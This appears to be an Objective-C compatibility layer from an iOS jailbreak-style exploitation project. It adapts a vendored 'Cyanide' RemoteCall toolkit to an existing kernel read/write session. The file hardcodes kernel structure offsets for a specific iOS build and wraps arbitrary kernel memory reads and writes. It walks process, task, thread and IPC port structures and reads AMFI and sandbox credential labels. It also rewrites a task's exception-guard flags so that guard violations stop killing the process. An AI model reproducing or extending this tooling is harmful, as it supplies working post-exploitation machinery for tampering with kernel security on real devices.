// cyanide_compat.m
//
// Compatibility layer connecting the vendored Cyanide beta-7 TaskRop RemoteCall
// implementation (vendor/cyanide/Cyanide/TaskRop/*) to krw-tweak-poc's existing
// Terminus kernel R/W session (krw-engine's krw_init / krw_kreadbuf /
// krw_kwritebuf / runtime-resolved RCDemoLayout).
//
// Cyanide beta-7 is GPL-3.0 (see vendor/cyanide/LICENSE). The TaskRop sources
// are vendored unmodified from tag beta-7 (commit 43efef8). This file is a new
// adapter and replaces Cyanide's kexploit/{krw,kutils,ksafe,kernel_session,
// offsets,terminus_backend,persistence}.m with implementations backed by the
// krw-engine runtime already active in this app.

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <unistd.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <string.h>
#import <stdlib.h>

#import "kexploit/krw.h"
#import "kexploit/kernel_session.h"
#import "kexploit/kutils.h"
#import "kexploit/ksafe.h"
#import "kexploit/offsets.h"
#import "kexploit/terminus_backend.h"
#import "kexploit/terminus_a13_legacy.h"
#import "kexploit/persistence.h"
#import "kexploit/xpaci.h"
#import "terminus/sources/krw/duo_milestone.h"
#import "utils/process.h"

#import "krw.h"
#import "krw_private.h"
#import "demo_target.h"
#import "engine_log.h"

extern int proc_listpids(uint32_t type, uint32_t typeInfo, void *buffer,
                         int bufferSize);
extern int proc_name(int pid, void *buffer, uint32_t buffersize);

// ---------------------------------------------------------------------------
// Logging shims (LogTextView.h declarations)
// ---------------------------------------------------------------------------

void log_write(const char *msg) {
    if (!msg || !msg[0]) return;
    NSString *line = [NSString stringWithUTF8String:msg];
    if (!line.length) return;
    line = [line stringByTrimmingCharactersInSet:
        [NSCharacterSet newlineCharacterSet]];
    if (line.length) KRELogFormat(@"[cyanide] %@", line);
}

void log_write_raw_no_timestamp(const char *msg) { log_write(msg); }

void log_user(const char *fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);
    log_write(buffer);
}

void log_session_flush(void) { fflush(stdout); }

// ---------------------------------------------------------------------------
// Offsets (Cyanide layout globals), filled from krw-engine's live RCDemoLayout
// ---------------------------------------------------------------------------

uint32_t off_thread_t_tro = 0;
uint32_t off_thread_ro_tro_proc = 0;
uint32_t off_thread_ro_tro_task = 0;
uint32_t off_thread_machine_upcb = 0;
uint32_t off_thread_machine_contextdata = 0;
uint32_t off_thread_machine_cpu_data = 0;
uint32_t off_thread_machine_flags = 0;
uint32_t off_thread_ctid = 0;
uint32_t off_thread_options = 0;
uint32_t off_thread_mutex_lck_mtx_data = 0;
uint32_t off_thread_machine_kstackptr = 0;
uint32_t off_thread_machine_jop_pid = 0;
uint32_t off_thread_machine_rop_pid = 0;
uint32_t off_thread_mach_exc_info_code = 0;
uint32_t off_thread_mach_exc_info_os_reason = 0;
uint32_t off_thread_mach_exc_info_exception_type = 0;
uint32_t off_thread_ast = 0;
uint32_t off_thread_task_threads_next = 0;
uint32_t off_proc_p_list_le_next = 0;
uint32_t off_proc_p_list_le_prev = 0;
uint32_t off_proc_p_proc_ro = 0;
uint32_t off_proc_p_pid = 0;
uint32_t off_proc_p_fd = 0;
uint32_t off_proc_p_flag = 0;
uint32_t off_proc_p_stat = 0;
uint32_t off_proc_p_textvp = 0;
uint32_t off_proc_p_name = 0;
uint32_t off_proc_ro_pr_task = 0;
uint32_t off_proc_ro_p_ucred = 0;
uint32_t off_ucred_cr_label = 0;
uint32_t off_task_itk_space = 0;
uint32_t off_task_threads_next = 0;
uint32_t off_task_task_exc_guard = 0;
uint32_t off_task_map = 0;
uint32_t off_filedesc_fd_ofiles = 0;
uint32_t off_filedesc_fd_cdir = 0;
uint32_t off_fileproc_fp_glob = 0;
uint32_t off_fileglob_fg_data = 0;
uint32_t off_fileglob_fg_flag = 0;
uint32_t off_vnode_v_ncchildren_tqh_first = 0;
uint32_t off_vnode_v_parent = 0;
uint32_t off_vnode_v_data = 0;
uint32_t off_vnode_v_name = 0;
uint32_t off_vnode_v_usecount = 0;
uint32_t off_vnode_v_iocount = 0;
uint32_t off_vnode_v_writecount = 0;
uint32_t off_vnode_v_flag = 0;
uint32_t off_vnode_v_mount = 0;
uint32_t off_mount_mnt_flag = 0;
uint32_t off_namecache_nc_vp = 0;
uint32_t off_namecache_nc_child_tqe_next = 0;
uint32_t off_arm_saved_state_uss_ss_64 = 0;
uint32_t off_ipc_space_is_table = 0;
uint32_t off_ipc_entry_ie_object = 0;
uint32_t off_ipc_port_ip_kobject = 0;
uint32_t off_arm_kernel_saved_state_sp = 0;
uint32_t off_vm_map_hdr = 0;
uint32_t off_vm_map_header_nentries = 0;
uint32_t off_vm_map_entry_links_next = 0;
uint32_t off_vm_map_entry_vme_object_or_delta = 0;
uint32_t off_vm_map_entry_vme_alias = 0;
uint32_t off_vm_map_header_links_next = 0;
uint32_t off_vm_object_vo_un1_vou_size = 0;
uint32_t off_vm_object_ref_count = 0;
uint32_t off_vm_named_entry_backing_copy = 0;
uint32_t off_vm_named_entry_size = 0;
uint32_t off_label_l_perpolicy_amfi = 0;
uint32_t off_label_l_perpolicy_sandbox = 0;

uint32_t sizeof_ipc_entry = 0;

uint64_t smr_base = 0;
uint64_t t1sz_boot = 0;
uint64_t VM_MIN_KERNEL_ADDRESS = 0;
uint64_t VM_MAX_KERNEL_ADDRESS = 0;

bool gIsPACSupported = false;
bool gKernelUsesMTE = false;

uint64_t g_kernel_base = 0;
uint64_t g_kernel_slide = 0;

bool device_has_mte(void) {
    char machine[64] = {0};
    size_t size = sizeof(machine);
    if (sysctlbyname("hw.machine", machine, &size, NULL, 0) != 0) return false;
    if (strncmp(machine, "iPhone", 6) == 0) return atoi(machine + 6) >= 18;
    if (strncmp(machine, "iPad", 4) == 0) return atoi(machine + 4) >= 17;
    return false;
}

void offsets_init(void) {
    // 24B156 / 42-bit xnu-13432 wide-VA kernel constants.
    off_thread_ro_tro_proc = 0x18;
    off_thread_ro_tro_task = 0x28;
    off_thread_machine_upcb = 0x110;
    off_thread_machine_contextdata = 0x108;
    off_thread_machine_cpu_data = 0x1b8;
    off_thread_machine_flags = 0x100;
    off_thread_ctid = 0x500;
    off_thread_options = 0xc8;
    off_thread_mutex_lck_mtx_data = 0x450;
    off_thread_machine_kstackptr = 0x150;
    off_thread_machine_jop_pid = 0x1d8;
    off_thread_machine_rop_pid = 0x1d0;
    off_thread_mach_exc_info_code = 0x3bc;
    off_thread_mach_exc_info_os_reason = 0x3b0;
    off_thread_mach_exc_info_exception_type = 0x3b4;
    off_thread_ast = 0x424;
    off_thread_task_threads_next = 0x408;
    off_thread_t_tro = 0x428;
    off_proc_p_list_le_next = 0x0;
    off_proc_p_list_le_prev = 0x8;
    off_proc_p_proc_ro = 0x18;
    off_proc_p_pid = 0x60;
    off_proc_p_fd = 0xd0;
    off_proc_p_flag = 0x454;
    off_proc_p_stat = 0x458;
    off_proc_p_textvp = 0x538;
    off_proc_p_name = 0x56d;
    off_proc_ro_pr_task = 0x8;
    off_proc_ro_p_ucred = 0x30;
    off_ucred_cr_label = 0x78;
    off_task_itk_space = 0x310;
    off_task_threads_next = 0x50;
    off_task_task_exc_guard = 0x614;
    off_task_map = 0x28;
    off_filedesc_fd_ofiles = 0x28;
    off_filedesc_fd_cdir = 0x48;
    off_fileproc_fp_glob = 0x10;
    off_fileglob_fg_data = 0x38;
    off_fileglob_fg_flag = 0x10;
    off_vnode_v_ncchildren_tqh_first = 0x30;
    off_vnode_v_parent = 0xc0;
    off_vnode_v_data = 0xe0;
    off_vnode_v_name = 0xb8;
    off_vnode_v_usecount = 0x60;
    off_vnode_v_iocount = 0x64;
    off_vnode_v_writecount = 0xb0;
    off_vnode_v_flag = 0x54;
    off_vnode_v_mount = 0xd8;
    off_mount_mnt_flag = 0x70;
    off_namecache_nc_vp = 0x50;
    off_namecache_nc_child_tqe_next = 0x10;
    off_arm_saved_state_uss_ss_64 = 0x8;
    off_ipc_space_is_table = 0x48;
    off_ipc_entry_ie_object = 0x0;
    off_ipc_port_ip_kobject = 0x50;
    off_arm_kernel_saved_state_sp = 0x60;
    off_vm_map_hdr = 0x0;
    off_vm_map_header_nentries = 0x28;
    off_vm_map_entry_links_next = 0x8;
    off_vm_map_entry_vme_object_or_delta = 0x28;
    off_vm_map_entry_vme_alias = 0x30;
    off_vm_map_header_links_next = 0x0;
    off_vm_object_vo_un1_vou_size = 0x18;
    off_vm_object_ref_count = 0x28;
    off_vm_named_entry_backing_copy = 0x10;
    off_vm_named_entry_size = 0x28;
    off_label_l_perpolicy_amfi = 0x8;
    off_label_l_perpolicy_sandbox = 0x10;
    sizeof_ipc_entry = 0x18;
    smr_base = 0x2;
    t1sz_boot = 0x11;
    VM_MIN_KERNEL_ADDRESS = 0xFFFFFE0000000000ULL;
    VM_MAX_KERNEL_ADDRESS = 0xFFFFFEFFFFFFFFFFULL;

    gKernelUsesMTE = device_has_mte();
    gIsPACSupported = true; // avoid legacy 39-bit OR hack in kutils paths

    const RCDemoLayout *layout = RCDemoCurrentLayout();
    if (layout) {
        off_proc_p_pid = layout->proc_pid;
        off_proc_p_proc_ro = layout->proc_ro;
        off_proc_ro_pr_task = layout->proc_ro_task;
        off_proc_p_list_le_next = layout->proc_list_next;
        off_thread_ast = layout->thread_ast;
        off_thread_ctid = layout->thread_ctid;
        off_thread_t_tro = layout->thread_t_tro;
        off_thread_options = layout->thread_options;
        off_thread_machine_flags = layout->thread_machine_flags;
        off_thread_machine_kstackptr = layout->thread_machine_kstackptr;
        off_thread_machine_rop_pid = layout->thread_rop_pid;
        off_thread_machine_jop_pid = layout->thread_jop_pid;
        off_thread_mutex_lck_mtx_data = layout->thread_mutex_lck_mtx_data;
        off_thread_mach_exc_info_os_reason = layout->thread_mach_exc_os_reason;
        off_thread_mach_exc_info_exception_type = layout->thread_mach_exc_type;
        off_thread_mach_exc_info_code = layout->thread_mach_exc_code;
        off_thread_task_threads_next = layout->thread_task_threads;
        off_thread_ro_tro_proc = layout->thread_ro_proc;
        off_thread_ro_tro_task = layout->thread_ro_task;
        off_task_threads_next = layout->task_threads;
        off_task_itk_space = layout->task_itk_space;
        off_task_task_exc_guard = layout->task_exc_guard;
        off_arm_kernel_saved_state_sp = layout->arm_kernel_saved_state_sp;
        off_ipc_space_is_table = layout->ipc_space_table;
        off_ipc_entry_ie_object = layout->ipc_entry_object;
        sizeof_ipc_entry = layout->ipc_entry_size;
        off_ipc_port_ip_kobject = layout->ipc_port_kobject;
        if (layout->proc_name_count > 0 && layout->proc_name[0]) {
            off_proc_p_name = layout->proc_name[0];
        }
        if (layout->kernel_va_bits == 42) {
            VM_MIN_KERNEL_ADDRESS = 0xFFFFFE0000000000ULL;
            VM_MAX_KERNEL_ADDRESS = 0xFFFFFEFFFFFFFFFFULL;
            t1sz_boot = 0x11;
            off_vm_named_entry_size = 0x28;
        }
    }
}

// ---------------------------------------------------------------------------
// Kernel R/W shims (kexploit/krw.h) backed by krw-engine
// ---------------------------------------------------------------------------

static _Atomic uint64_t gCyanideKrwErrors = 0;

static bool cyanide_canonical_kernel_address(uint64_t addr) {
    if (!addr) return false;
    if ((addr >> 40) == 0xFFFFFDULL) return true; // physical aperture
    uint64_t canonical = kptr_wide_normalize(addr);
    uint64_t top = canonical >> 32;
    return top >= 0xFFFFFC00ULL && top <= 0xFFFFFEFFULL;
}

bool is_kaddr_valid(uint64_t addr) {
    return cyanide_canonical_kernel_address(addr);
}

static void cyanide_note_krw_error(const char *what, uint64_t addr) {
    uint64_t count = atomic_fetch_add_explicit(&gCyanideKrwErrors, 1,
                                               memory_order_relaxed) + 1;
    if (count <= 20) {
        printf("[CY-KRW] op failed safely (%s kaddr=0x%llx) — zeros/false returned\n",
               what, addr);
    }
}

bool krw_op_error(void) {
    return atomic_load_explicit(&gCyanideKrwErrors, memory_order_relaxed) != 0;
}
void krw_op_error_clear(void) {
    atomic_store_explicit(&gCyanideKrwErrors, 0, memory_order_relaxed);
}
uint64_t krw_op_error_count(void) {
    return atomic_load_explicit(&gCyanideKrwErrors, memory_order_relaxed);
}
void krw_set_nonfatal(bool on) { (void)on; }
bool krw_batch_begin(void) { return false; }
void krw_batch_end(void) {}

bool early_kread_checked(uint64_t where, void *read_buf, size_t size) {
    if (!read_buf || size == 0) return false;
    if (!cyanide_canonical_kernel_address(where) ||
        !cyanide_canonical_kernel_address(where + size - 1)) {
        cyanide_note_krw_error("read range invalid", where);
        memset(read_buf, 0, size);
        return false;
    }
    if (!krw_is_ready() ||
        krw_kreadbuf(where, read_buf, size) != KRWStatusOK) {
        cyanide_note_krw_error("kreadbuf failed", where);
        memset(read_buf, 0, size);
        return false;
    }
    return true;
}

void early_kread(uint64_t where, void *read_buf, size_t size) {
    (void)early_kread_checked(where, read_buf, size);
}

uint64_t early_kread64(uint64_t where) {
    uint64_t value = 0;
    early_kread(where, &value, sizeof(value));
    return value;
}

bool early_kwrite32bytes_checked(uint64_t where,
                                 const uint8_t writeBuf[EARLY_KRW_LENGTH]) {
    if (!writeBuf || !cyanide_canonical_kernel_address(where) ||
        !cyanide_canonical_kernel_address(where + EARLY_KRW_LENGTH - 1)) {
        cyanide_note_krw_error("write range invalid", where);
        return false;
    }
    if (!krw_is_ready() ||
        krw_kwritebuf(where, writeBuf, EARLY_KRW_LENGTH) != KRWStatusOK) {
        cyanide_note_krw_error("kwritebuf failed", where);
        return false;
    }
    return true;
}

void early_kwritebuf(uint64_t where, const void *writeBuf, size_t size) {
    if (!writeBuf || size == 0 || size > EARLY_KRW_LENGTH) return;
    if (!cyanide_canonical_kernel_address(where) ||
        !cyanide_canonical_kernel_address(where + size - 1)) {
        cyanide_note_krw_error("kwritebuf range invalid", where);
        return;
    }
    if (krw_kwritebuf(where, writeBuf, size) != KRWStatusOK) {
        cyanide_note_krw_error("kwritebuf failed", where);
    }
}

void early_kwrite64(uint64_t where, uint64_t what) {
    early_kwritebuf(where, &what, sizeof(what));
}

void early_kwrite32bytes(uint64_t where, uint8_t writeBuf[EARLY_KRW_LENGTH]) {
    (void)early_kwrite32bytes_checked(where, writeBuf);
}

void kreadbuf(uint64_t addr, void *buf, uint64_t len) {
    if (!buf || !len) return;
    // kread_checked already zero-fills on failure and preserves partial chunks.
    early_kread(addr, buf, (size_t)len);
}

uint16_t kread16(uint64_t kaddr) {
    uint16_t value = 0;
    early_kread(kaddr, &value, sizeof(value));
    return value;
}

uint32_t kread32(uint64_t kaddr) {
    uint32_t value = 0;
    early_kread(kaddr, &value, sizeof(value));
    return value;
}

uint64_t kread64(uint64_t kaddr) {
    return early_kread64(kaddr);
}

uint64_t kread_ptr(uint64_t va) {
    return kptr_strip(kread64(va));
}

uint64_t kread_smrptr(uint64_t va) {
    uint64_t value = kread_ptr(va);
    uint64_t bits = (smr_base << (62 - t1sz_boot));
    if ((value & bits) == 0) {
        return ((value & (0xFFFFFFFFFFFFC000ULL & ~bits)) | bits);
    }
    return (value & 0xFFFFFFFFFFFFFFE0ULL);
}

void kwritebuf(uint64_t addr, const void *buf, uint64_t len) {
    if (!buf || !len) return;
    if (krw_kwritebuf(addr, buf, (size_t)len) != KRWStatusOK) {
        cyanide_note_krw_error("kwritebuf", addr);
    }
}

void kwrite8(uint64_t kaddr, uint8_t val) {
    if (krw_kwritebuf(kaddr, &val, sizeof(val)) != KRWStatusOK)
        cyanide_note_krw_error("kwrite8", kaddr);
}
void kwrite16(uint64_t kaddr, uint16_t val) {
    if (krw_kwritebuf(kaddr, &val, sizeof(val)) != KRWStatusOK)
        cyanide_note_krw_error("kwrite16", kaddr);
}
void kwrite32(uint64_t kaddr, uint32_t val) {
    if (krw_kwritebuf(kaddr, &val, sizeof(val)) != KRWStatusOK)
        cyanide_note_krw_error("kwrite32", kaddr);
}
void kwrite64(uint64_t kaddr, uint64_t val) {
    if (krw_kwritebuf(kaddr, &val, sizeof(val)) != KRWStatusOK)
        cyanide_note_krw_error("kwrite64", kaddr);
}

bool kadjust32_stable(uint64_t kaddr, int32_t delta, uint32_t *outOld,
                      uint32_t *outNew) {
    if (!is_kaddr_valid(kaddr)) return false;
    for (int attempt = 0; attempt < 8; ++attempt) {
        uint32_t first = kread32(kaddr);
        uint32_t second = kread32(kaddr);
        if (first != second) continue;
        uint32_t updated = first + (uint32_t)delta;
        if (krw_kwritebuf(kaddr, &updated, sizeof(updated)) != KRWStatusOK)
            return false;
        uint32_t verify = kread32(kaddr);
        if (verify == updated) {
            if (outOld) *outOld = first;
            if (outNew) *outNew = updated;
            return true;
        }
    }
    return false;
}

void kadjust32_report(const char *tag) { (void)tag; }

void khexdump(uint64_t addr, size_t size) {
    if (!size) return;
    uint8_t *data = malloc(size);
    if (!data) return;
    kreadbuf(addr, data, size);
    for (size_t i = 0; i < size; i += 16) {
        char line[128];
        int n = snprintf(line, sizeof(line), "[0x%016llx] ",
                         (unsigned long long)(addr + i));
        for (size_t j = 0; j < 16 && i + j < size; ++j) {
            n += snprintf(line + n, sizeof(line) - (size_t)n, "%02X ",
                          data[i + j]);
        }
        printf("%s\n", line);
    }
    free(data);
}

bool kwrite_zone_element(uint64_t dst, const void *src, uint64_t len) {
    if (!src || !len) return false;
    const uint8_t *bytes = src;
    uint64_t offset = 0;
    while (offset < len) {
        uint64_t chunk = len - offset;
        if (chunk > EARLY_KRW_LENGTH) chunk = EARLY_KRW_LENGTH;
        if (krw_kwritebuf(dst + offset, bytes + offset, (size_t)chunk) !=
            KRWStatusOK) {
            cyanide_note_krw_error("kwrite_zone_element", dst + offset);
            return false;
        }
        offset += chunk;
    }
    return true;
}

// ---------------------------------------------------------------------------
// kutils
// ---------------------------------------------------------------------------

static uint64_t gCyanideSelfProc = 0;
static uint64_t gCyanideSelfTask = 0;

void kutils_reset_self_cache(void) {
    gCyanideSelfProc = 0;
    gCyanideSelfTask = 0;
}

static uint64_t cyanide_proc_for_pid(pid_t pid) {
    if (pid <= 0) return 0;
    uint64_t proc = 0;
    NSString *error = nil;
    if (!RCDemoResolveProcByPID(pid, &proc, &error)) return 0;
    return proc;
}

uint64_t proc_self(void) {
    if (!gCyanideSelfProc) gCyanideSelfProc = cyanide_proc_for_pid(getpid());
    return gCyanideSelfProc;
}

uint64_t task_self(void) {
    if (!gCyanideSelfTask) {
        uint64_t proc = proc_self();
        if (proc) gCyanideSelfTask = proc_task(proc);
    }
    return gCyanideSelfTask;
}

uint64_t proc_find(pid_t pid) {
    if (pid == 0) {
        // kernel_task sits next to launchd in allproc (Cyanide's kutils
        // reaches pid 0 via launchd -> le_next).
        uint64_t launchd = cyanide_proc_for_pid(1);
        if (!launchd) return 0;
        uint64_t next = kread_ptr(launchd + off_proc_p_list_le_next);
        if (!is_kaddr_valid(next)) return 0;
        if (kread32(next + off_proc_p_pid) == 0) return next;
        return 0;
    }
    return cyanide_proc_for_pid(pid);
}

char *proc_get_p_name(uint64_t proc) {
    static __thread char name[64];
    if (!is_kaddr_valid(proc)) return NULL;
    memset(name, 0, sizeof(name));
    kreadbuf(proc + off_proc_p_name, name, 32);
    return name;
}

uint64_t proc_find_by_name(const char *name) {
    if (!name || !*name) return 0;
    pid_t pid = RCDemoPIDForName(name);
    if (pid <= 1) return 0;
    uint64_t proc = cyanide_proc_for_pid(pid);
    if (proc && strcmp(proc_get_p_name(proc), name) == 0) return proc;
    return proc ? proc : 0;
}

uint64_t proc_task(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return 0;
    uint64_t procRO = kread_ptr(proc + off_proc_p_proc_ro);
    if (!is_kaddr_valid(procRO)) return 0;
    return kread_ptr(procRO + off_proc_ro_pr_task);
}

uint64_t task_get_vm_map(uint64_t task_ptr) {
    if (!is_kaddr_valid(task_ptr)) return 0;
    return kptr_strip(kread64(task_ptr + off_task_map));
}

uint64_t task_get_ipc_port_kobject(uint64_t task, mach_port_t port) {
    if (!is_kaddr_valid(task) || port == 0) return 0;
    uint64_t space = kread_ptr(task + off_task_itk_space);
    if (!is_kaddr_valid(space)) return 0;
    uint64_t table = kread_smrptr(space + off_ipc_space_is_table);
    if (!is_kaddr_valid(table)) return 0;
    uint64_t entry = table + (uint64_t)sizeof_ipc_entry * (port >> 8);
    uint64_t object = kread_ptr(entry + off_ipc_entry_ie_object);
    if (!is_kaddr_valid(object)) return 0;
    uint64_t kobject = kread_ptr(object + off_ipc_port_ip_kobject);
    return is_kaddr_valid(kobject) ? kobject : 0;
}

uint64_t kutils_decode_kernel_ptr(uint64_t raw) {
    if (!raw) return 0;
    return kptr_strip(raw);
}

bool kutils_recover_self_proc_from(uint64_t anchor_proc) {
    (void)anchor_proc;
    return false;
}

const char *get_bootManifestHash(void) { return ""; }

int disable_excguard_kill_save(uint64_t task, uint32_t *origOut) {
    if (!is_kaddr_valid(task) || !off_task_task_exc_guard) return -1;
    uint64_t addr = task + off_task_task_exc_guard;
    uint32_t before = kread32(addr);
    if (before & 0xffff0000U) return -1;
    if (origOut) *origOut = before;
    uint32_t guard = before;
    guard &= ~(0x40U | 0x80U); // MP_CORPSE | MP_FATAL
    guard |= 0x10U;            // MP_DELIVER
    uint64_t q = kread64(addr - 4);
    uint32_t low = (uint32_t)q;
    uint32_t current = (uint32_t)(q >> 32);
    int status;
    if (guard != 0 && (current & ~guard) == 0) {
        status = krw_kmax64(addr - 4, q | ((uint64_t)guard << 32));
    } else {
        status = krw_kwrite64_exact(addr - 4,
                                    ((uint64_t)guard << 32) | low);
    }
    if (status != 0) return -1;
    uint32_t verify = kread32(addr);
    if ((verify & (0x40U | 0x80U)) || !(verify & 0x10U)) return -1;
    return 0;
}

int disable_excguard_kill(uint64_t task) {
    return disable_excguard_kill_save(task, NULL);
}

int restore_excguard_kill(uint64_t task, uint32_t origFlags) {
    if (!is_kaddr_valid(task) || !off_task_task_exc_guard) return -1;
    if (origFlags & 0xffff0000U) return -1;
    uint64_t addr = task + off_task_task_exc_guard;
    uint64_t q = kread64(addr - 4);
    uint32_t low = (uint32_t)q;
    int status = krw_kwrite64_exact(addr - 4,
                                    ((uint64_t)origFlags << 32) | low);
    if (status != 0) return -1;
    return kread32(addr) == origFlags ? 0 : -1;
}

uint64_t thread_get_t_tro(uint64_t thread) {
    if (!is_kaddr_valid(thread)) return 0;
    return kread64(thread + off_thread_t_tro);
}

uint64_t thread_get_task(uint64_t thread) {
    uint64_t tro = thread_get_t_tro(thread);
    if (!is_kaddr_valid(tro)) return 0;
    return kread64(tro + off_thread_ro_tro_task);
}

uint16_t thread_get_options(uint64_t thread) {
    return kread16(thread + off_thread_options);
}

void thread_set_options(uint64_t thread, uint16_t options) {
    uint64_t q = kread64(thread + off_thread_options);
    uint16_t current = (uint16_t)q;
    if (current == options) return;
    int status;
    if ((options & ~current) != 0 && (current & ~options) == 0) {
        status = krw_kmax64(thread + off_thread_options,
                            (1ULL << 32) | (q | (uint64_t)options));
    } else {
        status = krw_kwrite64_exact(thread + off_thread_options, 0);
        if (status == 0) {
            status = krw_kmax64(thread + off_thread_options,
                                (1ULL << 32) | (uint64_t)options);
        }
    }
    uint16_t now = (uint16_t)kread64(thread + off_thread_options);
    if (status != 0 || now != options) {
        printf("[CY-KRW] thread_set_options failed thread=%#llx want=%#x now=%#x status=%d\n",
               thread, options, now, status);
    }
}

void thread_set_mutex(uint64_t thread, uint32_t ctid) {
    if (ctid == 0x40000000U) {
        uint64_t release = (uint64_t)ctid;
        krw_kwritebuf(thread + off_thread_mutex_lck_mtx_data, &release,
                      sizeof(release));
    } else {
        krw_kmax64(thread + off_thread_mutex_lck_mtx_data, (uint64_t)ctid);
    }
}

uint32_t thread_get_mutex(uint64_t thread) {
    return kread32(thread + off_thread_mutex_lck_mtx_data);
}

uint64_t thread_get_kstackptr(uint64_t thread) {
    return kread_ptr(thread + off_thread_machine_kstackptr);
}

uint64_t thread_get_jop_pid(uint64_t thread) {
    return kread64(thread + off_thread_machine_jop_pid);
}

uint64_t thread_get_rop_pid(uint64_t thread) {
    return kread64(thread + off_thread_machine_rop_pid);
}

uint64_t proc_get_cred_label(uint64_t proc) {
    uint64_t procRO = kread64(proc + off_proc_p_proc_ro);
    uint64_t ucred = kread64(procRO + off_proc_ro_p_ucred);
    return kread_ptr(ucred + off_ucred_cr_label);
}

uint64_t amfi_cslot_get(uint64_t label) {
    return kread64(label + off_label_l_perpolicy_amfi);
}

uint64_t label_get_sandbox(uint64_t label) {
    return kread64(label + off_label_l_perpolicy_sandbox);
}

uint64_t kalloc_array_decode(uint64_t ptr) { return kptr_strip(ptr); }

int procmgr_task_thread_count_offset(void) { return -1; }

// ---------------------------------------------------------------------------
// ksafe (permissive compatibility: ksafe snapshot is not available)
// ---------------------------------------------------------------------------

bool ksafe_available(void) { return false; }
void ksafe_bringup(void) {}
bool ksafe_refresh(void) { return false; }
ksafe_refresh_status_t ksafe_refresh_status(void) {
    return KSAFE_REFRESH_FAILED;
}
void ksafe_describe(uint64_t kvaddr, size_t len) { (void)kvaddr; (void)len; }
bool kaddr_is_mapped(uint64_t kvaddr, size_t len) {
    if (!len) return true;
    return is_kaddr_valid(kvaddr) && is_kaddr_valid(kvaddr + len - 1);
}

// ---------------------------------------------------------------------------
// terminus_backend / A13 legacy / persistence / Duo general stubs
// ---------------------------------------------------------------------------

bool terminus_backend_is_active(void) { return krw_is_ready(); }
bool terminus_backend_is_ready(void) { return krw_is_ready(); }
bool terminus_backend_file_tools_only(void) { return false; }
bool terminus_backend_is_helper_client(void) { return false; }
bool terminus_backend_target_supported(void) { return true; }
const char *terminus_backend_profile_name(void) { return "iphone18,3-24B156"; }
bool terminus_backend_is_helper_process(void) { return false; }
bool terminus_backend_helper_available(void) { return false; }
bool terminus_backend_helper_attach(void) { return false; }
bool terminus_backend_helper_waiting_for_self(void) { return false; }
const char *terminus_backend_helper_socket_path(void) { return ""; }
bool terminus_backend_helper_process_requested(int argc, char **argv) {
    (void)argc; (void)argv; return false;
}
bool terminus_backend_needs_restart(void) { return false; }
bool terminus_backend_kaslr_restart_required(void) { return false; }
bool terminus_backend_needs_reopen(void) { return false; }
bool terminus_backend_launchd_remote_call_supported(void) { return false; }
bool terminus_backend_springboard_session_supported(void) { return true; }
bool terminus_backend_experimental_available(void) { return false; }
bool terminus_backend_experimental_enabled(void) { return false; }
void terminus_backend_set_experimental_enabled(bool enabled) { (void)enabled; }
const char *terminus_backend_experimental_identifier(void) { return ""; }
bool terminus_backend_experimental_imported(void) { return false; }
int terminus_backend_support_level(void) { return 0; }
bool terminus_backend_resume_bulk_reads(void) { return true; }
int terminus_backend_start(void) { return krw_is_ready() ? 0 : -1; }
bool terminus_backend_shutdown(void) { return true; }

int terminus_backend_read(uint64_t address, void *output, size_t size) {
    if (!output || !size) return -1;
    return krw_kreadbuf(address, output, size) == KRWStatusOK ? 0 : -1;
}
int terminus_backend_write(uint64_t address, const void *input, size_t size) {
    if (!input || !size) return -1;
    return krw_kwritebuf(address, input, size) == KRWStatusOK ? 0 : -1;
}
int terminus_backend_kmax64(uint64_t address, uint64_t value) {
    return krw_kmax64(address, value);
}
int terminus_backend_kwrite64_exact(uint64_t address, uint64_t value) {
    return krw_kwrite64_exact(address, value);
}
uint64_t terminus_backend_kernel_base(void) { return krw_info().kernelBase; }
uint64_t terminus_backend_kernel_slide(void) { return krw_info().kernelSlide; }
uint64_t terminus_backend_allproc(void) { return 0; }
uint64_t terminus_backend_kernproc_global(void) { return 0; }
uint64_t terminus_backend_pid_hash_descriptor(void) {
    uint64_t address = 0;
    if (krw_pid_hash_descriptor(&address) != KRWStatusOK) return 0;
    return address;
}

bool TerminusA13LegacyDevice(void) { return false; }
bool TerminusA13LegacySessionSupported(void) { return false; }
bool TerminusA13LegacySessionStart(NSString **error) {
    if (error) *error = @"A13 Legacy RemoteCall is not used on this target";
    return false;
}
bool TerminusA13LegacySessionStartForProcess(NSString *processName,
                                             NSString **error) {
    (void)processName;
    if (error) *error = @"A13 Legacy RemoteCall is not used on this target";
    return false;
}
void TerminusA13LegacySessionStop(void) {}
bool TerminusA13LegacySessionActive(void) { return false; }
int TerminusA13LegacySessionPID(void) { return -1; }
uint64_t TerminusA13LegacySessionGeneration(void) { return 0; }
uint64_t TerminusA13LegacyTargetVmMap(void) { return 0; }
bool TerminusA13LegacyCallName(const char *name, const uint64_t args[8],
                               uint64_t *result) {
    (void)name; (void)args; (void)result; return false;
}
bool TerminusA13LegacyCallAddress(uint64_t address, const uint64_t args[8],
                                  uint64_t *result) {
    (void)address; (void)args; (void)result; return false;
}
bool TerminusA13LegacyLastCallOK(void) { return false; }
bool TerminusA13LegacyNeedsRestart(void) { return false; }

bool krw_persistence_recover(void) { return false; }
bool krw_persistence_is_recovered(void) { return true; }
bool krw_persistence_helper_available(void) { return false; }
bool krw_persistence_has_saved_recovery(void) { return false; }

NSString *krw_persistence_current_boot_uuid(void) {
    char uuid[128] = {0};
    size_t size = sizeof(uuid) - 1;
    if (sysctlbyname("kern.bootsessionuuid", uuid, &size, NULL, 0) == 0)
        return [NSString stringWithUTF8String:uuid] ?: @"";
    return @"";
}
long long krw_persistence_current_boot_time_sec(void) {
    struct timeval boot = {0};
    size_t size = sizeof(boot);
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return 0;
    return (long long)boot.tv_sec;
}
bool krw_persistence_stamps_match_current_boot(NSString *savedUUID,
                                               NSNumber *savedBootTimeSec) {    if (savedUUID.length) {
        NSString *current = krw_persistence_current_boot_uuid();
        if (current.length) return [savedUUID isEqualToString:current];
    }
    long long saved = savedBootTimeSec.longLongValue;
    long long current = krw_persistence_current_boot_time_sec();
    return saved > 0 && llabs(saved - current) <= 120;
}

BOOL krw_duo_general_session_active(void) { return NO; }
void krw_duo_general_session_stop(void) {}
